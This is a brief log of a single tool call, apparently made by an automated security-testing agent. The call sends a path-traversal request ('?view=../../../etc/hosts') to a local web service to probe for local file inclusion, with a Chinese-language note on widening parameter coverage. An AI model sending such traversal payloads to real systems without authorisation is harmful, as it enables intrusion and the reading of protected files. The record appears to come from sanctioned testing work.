# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s timeout, expect 200 OK with file content","directly_call_identifier":"test_lfi_via_view_param","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","url":"http://127.0.0.1:32786/?view=../../../etc/hosts"},"identifier":"probe_lfi_view_param","next_movements":[{"content":"发送 ?view=../../../etc/hosts 请求以扩大参数探测覆盖，若仍无响应则判定该向量被封控","id":"probe_lfi_view_param","op":"doing"}],"server_name":""}
```

